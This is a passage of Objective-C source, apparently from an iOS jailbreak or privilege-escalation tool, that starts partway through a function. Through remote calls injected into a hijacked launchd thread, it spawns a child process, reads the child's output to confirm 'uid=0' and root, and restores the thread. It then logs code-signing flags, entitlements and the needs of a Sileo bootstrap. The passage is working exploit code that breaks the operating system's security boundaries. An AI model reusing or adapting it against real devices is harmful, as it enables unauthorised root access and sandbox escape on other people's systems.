                                            uint64_t ca[1] = { (uint64_t)outFd };
                                            uint64_t cr = 0;
                                            cInt = KPRSessionCall(&ls, closeFn, ca, 1, NULL, 0, 6000, &cr, report, "sp.close_out") ? KPRRetInt32(cr) : -999;
                                        } else if (outFd >= 0) {
                                            uint64_t ca[1] = { (uint64_t)outFd };
                                            uint64_t cr = 0;
                                            cInt = KPRSessionCall(&ls, closeFn, ca, 1, NULL, 0, 6000, &cr, report, "sp.close_out_no_fa") ? KPRRetInt32(cr) : -999;
                                        }

                                        if (spawnCalled && spRet == 0) {
                                            uint64_t ua[1] = { 250000 };
                                            uint64_t ur = 0;
                                            KPRSessionCall(&ls, usleepFn, ua, 1, NULL, 0, 6000, &ur, report, "sp.usleep250ms");

                                            uint64_t roa[3] = { outPathAddr, O_RDONLY, 0 };
                                            uint64_t rfdRaw = 0;
                                            if (KPRSessionCall(&ls, openFn, roa, 2, NULL, 0, 6000, &rfdRaw, report, "sp.open_read")) {
                                                int32_t rfd = KPRRetInt32(rfdRaw);
                                                if (rfd >= 0) {
                                                    uint64_t msa[3] = { readBufAddr, 0, 1024 };
                                                    uint64_t msr = 0;
                                                    KPRSessionCall(&ls, memsetFn, msa, 3, NULL, 0, 6000, &msr, report, "sp.memset_readbuf");

                                                    uint64_t ra[3] = { (uint64_t)rfd, readBufAddr, 900 };
                                                    uint64_t nrRaw = 0;
                                                    BOOL rdOK = KPRSessionCall(&ls, readFn, ra, 3, NULL, 0, 6000, &nrRaw, report, "sp.read_out");
                                                    nread = rdOK ? (int64_t)nrRaw : -1;

                                                    uint64_t rca[1] = { (uint64_t)rfd };
                                                    uint64_t rcr = 0;
                                                    KPRSessionCall(&ls, closeFn, rca, 1, NULL, 0, 6000, &rcr, report, "sp.close_in");

                                                    if (nread > 0 && strstrFn) {
                                                        uint64_t sa[2] = { readBufAddr, lbufBase + uid0Off };
                                                        uint64_t sr1 = 0;
                                                        if (KPRSessionCall(&ls, strstrFn, sa, 2, NULL, 0, 6000, &sr1, report, "sp.strstr_uid0")) {
                                                            uid0Found = (sr1 != 0);
                                                        }
                                                        uint64_t sa2[2] = { readBufAddr, lbufBase + rootStrOff };
                                                        uint64_t sr2 = 0;
                                                        if (KPRSessionCall(&ls, strstrFn, sa2, 2, NULL, 0, 6000, &sr2, report, "sp.strstr_root")) {
                                                            rootFound = (sr2 != 0);
                                                        }
                                                    }
                                                }
                                            }
                                        }
                                    }

                                    BOOL ldRestore = KPRSessionStop(&ls, report, "spawn-ld");

                                    [report appendFormat:@"\nSPAWN SUMMARY:\n"
                                      "  outFd=%d close=%d\n"
                                      "  faInit=%d dup1=%d dup2=%d faDestroy=%d\n"
                                      "  posix_spawn called=%d ret=%d (0=OK)\n"
                                      "  child output nread=%lld bytes, contains 'uid=0'=%d, 'root'=%d\n"
                                      "  launchd thread restore clean=%d\n"
                                      "  app uid=%d (unchanged; child was spawned from launchd)\n",
                                     outFd, cInt, faInitRet, dup1Ret, dup2Ret, faDestRet,
                                     spawnCalled, spRet, (long long)nread, uid0Found, rootFound,
                                     ldRestore, getuid()];

                                    if (spawnCalled && spRet == 0 && uid0Found && ldRestore) {
                                        verdict = @"ROOT_SPAWN_UID0_PROVEN";
                                        summary = @"Root child proven: posix_spawn OK + uid=0 output";
                                    } else if (spawnCalled && spRet == 0) {
                                        verdict = @"ROOT_SPAWN_PROCESS_CREATED";
                                        summary = [NSString stringWithFormat:
                                            @"posix_spawn OK from launchd (nread=%lld uid0Str=%d rst=%d)",
                                            (long long)nread, uid0Found, ldRestore];
                                    } else {
                                        verdict = @"ROOT_SPAWN_POSIX_SPAWN_FAIL";
                                        summary = [NSString stringWithFormat:
                                            @"posix_spawn failed ret=%d (rst=%d)", spRet, ldRestore];
                                    }
                                }
                            } else {
                                BOOL ldRestore = KPRSessionStop(&ls, report, "spawn-ld");
                                verdict = @"ACCESS_LOOP_ABORTED";
                                summary = [NSString stringWithFormat:@"Access check aborted; restore=%d", ldRestore];
                            }
                        }
                    }
                }
            }
        }
    } @finally {
        KPS3EndBulkSession(bulkActive, report);
    }

    // Local app-side Sileo / bootstrap feasibility facts (no kernel I/O).
    typedef int (*KJCsopsFn)(pid_t, unsigned int, void *, size_t);
    KJCsopsFn csopsFn = (KJCsopsFn)dlsym(RTLD_DEFAULT, "csops");
    uint32_t csflags = 0;
    int csOk = (csopsFn && csopsFn(getpid(), 0, &csflags, sizeof(csflags)) == 0);
    BOOL hasPlatform = (KPCopySelfEntitlementValue(@"platform-application") != nil);
    BOOL hasGetTaskAllow = (KPCopySelfEntitlementValue(@"get-task-allow") != nil);

    [report appendFormat:@"\nSILEO / BOOTSTRAP NOTES (local app side):\n"
      "  csops status=0x%08x (valid=%d get_task_allow=%d platform_binary=%d)\n"
      "  entitlements: platform-application=%@ get-task-allow=%@\n"
      "  Full Sileo requires: jailbreak bootstrap (/var/jb or /), dpkg/apt, sh/coreutils,\n"
      "  launch constraints / trust cache acceptance for spawned binaries, and sandbox profile.\n",
     csOk ? csflags : 0, (csflags & 1) != 0, (csflags & 4) != 0, (csflags & 0x04000000) != 0,
     hasPlatform ? @"YES" : @"NO", hasGetTaskAllow ? @"YES" : @"NO"];

    self.lastRunPassed = [verdict isEqualToString:@"ROOT_SPAWN_UID0_PROVEN"];
    self.statusSummary = summary ?: @"Done";
    [report appendFormat:@"\nVERDICT: %@\n", verdict];
    return report;
}

@end
